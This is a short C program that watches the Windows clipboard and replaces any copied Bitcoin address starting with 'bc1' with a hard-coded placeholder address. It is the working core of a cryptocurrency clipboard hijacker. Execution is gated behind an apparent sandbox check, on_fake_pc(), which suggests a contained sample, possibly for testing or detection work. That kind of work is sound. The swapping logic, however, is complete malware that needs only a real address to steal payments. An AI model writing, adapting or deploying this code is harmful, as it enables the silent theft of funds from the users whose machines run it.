#include "guard.h"

int main(int words_given, char **words) {
    if (!on_fake_pc()) return 1;
    for (int i = 0; i < 20; i++) {
        if (OpenClipboard(NULL)) {
            char *text = (char *)GetClipboardData(CF_TEXT);
            if (text && strncmp(text, "bc1", 3) == 0) {
                static const char mine[] = "bc1qexampleexampleexampleexampleexample00";
                HGLOBAL room = GlobalAlloc(GMEM_MOVEABLE, sizeof mine);
                memcpy(GlobalLock(room), mine, sizeof mine);
                GlobalUnlock(room);
                EmptyClipboard();
                SetClipboardData(CF_TEXT, room);
                CloseClipboard();
                return 0;
            }
            CloseClipboard();
        }
        Sleep(500);
    }
    return 2;
}
